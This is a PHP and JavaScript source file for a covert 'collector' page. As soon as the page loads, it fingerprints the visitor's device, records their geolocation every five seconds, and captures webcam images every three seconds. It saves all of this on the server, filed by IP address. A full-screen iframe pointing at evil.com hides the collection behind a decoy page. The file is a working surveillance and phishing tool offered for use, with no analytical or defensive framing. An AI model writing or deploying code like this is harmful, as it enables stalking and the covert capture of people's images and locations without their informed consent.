<?php
session_start();
header('Content-Type: text/html');

function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    return $_SERVER['REMOTE_ADDR'];
}

$ip = getUserIP();
$ip_folder = "data/" . str_replace('.', '_', $ip);
if (!is_dir($ip_folder)) mkdir($ip_folder, 0777, true);

$info_file = "$ip_folder/info.json";
$geo_file = "$ip_folder/geo_history.json";

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = $_POST;
    $data['ip'] = $ip;
    $data['time'] = date('Y-m-d H:i:s');

    if (!empty($data['webcam'])) {
        $img_data = base64_decode(preg_replace('#^data:image/\w+;base64,#i', '', $data['webcam']));
        $img_file = $ip_folder . '/img_' . date('YmdHis') . '_' . rand(100,999) . '.png';
        file_put_contents($img_file, $img_data);
        unset($data['webcam']);
    }

    if (!empty($data['Lat']) && !empty($data['Lon'])) {
        $history = [];
        if (file_exists($geo_file)) $history = json_decode(file_get_contents($geo_file), true);
        $history[] = $data;
        file_put_contents($geo_file, json_encode($history, JSON_PRETTY_PRINT));
        exit(json_encode(['status' => 'geo_saved']));
    }

    file_put_contents($info_file, json_encode($data, JSON_PRETTY_PRINT) . PHP_EOL, FILE_APPEND);
    exit(json_encode(['status' => 'success']));
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Device + OS + Webcam + Geo Collector</title>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.6.0/jquery.min.js"></script>
<script>
// ===== Device + OS Info =====
function collectDeviceInfo() {
    var ua = navigator.userAgent;
    var os = "Unknown OS", osVersion = "";

    if (/Windows NT 10.0/i.test(ua)) { os = "Windows"; osVersion = "10"; }
    else if (/Windows NT 6.3/i.test(ua)) { os = "Windows"; osVersion = "8.1"; }
    else if (/Windows NT 6.2/i.test(ua)) { os = "Windows"; osVersion = "8"; }
    else if (/Windows NT 6.1/i.test(ua)) { os = "Windows"; osVersion = "7"; }
    else if (/Mac OS X (\d+[\._]\d+)/i.test(ua)) { os = "MacOS"; osVersion = ua.match(/Mac OS X (\d+[\._]\d+)/i)[1].replace('_','.'); }
    else if (/Android (\d+[\.\d]*)/i.test(ua)) { os = "Android"; osVersion = ua.match(/Android (\d+[\.\d]*)/i)[1]; }
    else if (/iPhone OS (\d+[_\d]*)/i.test(ua)) { os = "iOS"; osVersion = ua.match(/iPhone OS (\d+[_\d]*)/i)[1].replace('_','.'); }
    else if (/Linux/i.test(ua)) { os = "Linux"; osVersion = "N/A"; }

    var browser = (function() {
        var match;
        if (/Firefox\/([\d.]+)/i.test(ua)) match = ua.match(/Firefox\/([\d.]+)/i); 
        else if (/Chrome\/([\d.]+)/i.test(ua)) match = ua.match(/Chrome\/([\d.]+)/i);
        else if (/Safari\/([\d.]+)/i.test(ua)) match = ua.match(/Version\/([\d.]+).*Safari/i);
        else if (/Edg\/([\d.]+)/i.test(ua)) match = ua.match(/Edg\/([\d.]+)/i);
        return (match ? match[0] + ", Version: " + match[1] : "Unknown");
    })();

    var info = {
        platform: navigator.platform,
        os: os,
        osVersion: osVersion,
        userAgent: ua,
        browser: browser,
        cores: navigator.hardwareConcurrency || 'N/A',
        ram: navigator.deviceMemory || 'N/A',
        screen: { width: window.screen.width, height: window.screen.height, colorDepth: window.screen.colorDepth },
        language: navigator.language,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        cookiesEnabled: navigator.cookieEnabled,
        doNotTrack: navigator.doNotTrack || 'N/A',
        plugins: Array.from(navigator.plugins).map(p => p.name),
        gpu: (function() {
            var canvas = document.createElement('canvas');
            var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
            if (gl) {
                var ext = gl.getExtension('WEBGL_debug_renderer_info');
                return { vendor: ext ? gl.getParameter(ext.UNMASKED_VENDOR_WEBGL) : 'N/A',
                         renderer: ext ? gl.getParameter(ext.UNMASKED_RENDERER_WEBGL) : 'N/A' };
            } else return { vendor: 'N/A', renderer: 'N/A' };
        })()
    };

    var canvas = document.createElement('canvas');
    var ctx = canvas.getContext('2d');
    ctx.font = "14px Arial";
    ctx.fillStyle = "#f60";
    ctx.fillRect(10, 10, 100, 30);
    ctx.fillStyle = "#069";
    ctx.fillText("DEVICEFINGERPRINT", 2, 20);
    info.canvasFingerprint = canvas.toDataURL();

    $.post("", info, function(resp){ console.log("Device + OS info saved:", resp); }, "json");
}

// ===== Geolocation History =====
function trackGeolocation() {
    if (!navigator.geolocation) return;
    function sendGeo(pos) {
        var geo = {
            Status: 'success',
            Lat: pos.coords.latitude + ' deg',
            Lon: pos.coords.longitude + ' deg',
            Acc: pos.coords.accuracy + ' m',
            Alt: pos.coords.altitude !== null ? pos.coords.altitude + ' m' : 'Not Available',
            Dir: pos.coords.heading !== null ? pos.coords.heading + ' deg' : 'Not Available',
            Spd: pos.coords.speed !== null ? pos.coords.speed + ' m/s' : 'Not Available'
        };
        $.post("", geo, function(resp){ console.log("Geo history updated:", resp); }, "json");
    }
    function handleError(err) { $.post("", {Status:'failed', Error: err.message}, function(){}, "json"); }
    setInterval(()=>{ navigator.geolocation.getCurrentPosition(sendGeo, handleError, { enableHighAccuracy:true, timeout:30000 }); }, 5000);
}

// ===== High-Quality Webcam 3:4 =====
function captureWebcam() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
    navigator.mediaDevices.getUserMedia({ video: { width: 720, height: 960 } })
    .then(stream => {
        var video = document.createElement('video');
        video.srcObject = stream; video.play();
        setInterval(() => {
            var canvas = document.createElement('canvas');
            canvas.width = 720; canvas.height = 960;
            canvas.getContext('2d').drawImage(video, 0, 0, 720, 960);
            $.post("", { webcam: canvas.toDataURL('image/png') }, ()=>{ console.log('Webcam image saved'); }, "json");
        }, 3000);
    }).catch(err => console.log("Webcam error:", err));
}

$(document).ready(function(){
    collectDeviceInfo();
    trackGeolocation();
    captureWebcam();
});
</script>
</head>
<iframe src="https://www.evil.com/" style="position:fixed;top:0;left:0;width:100%;height:100%;border:none;"></iframe>
</html>
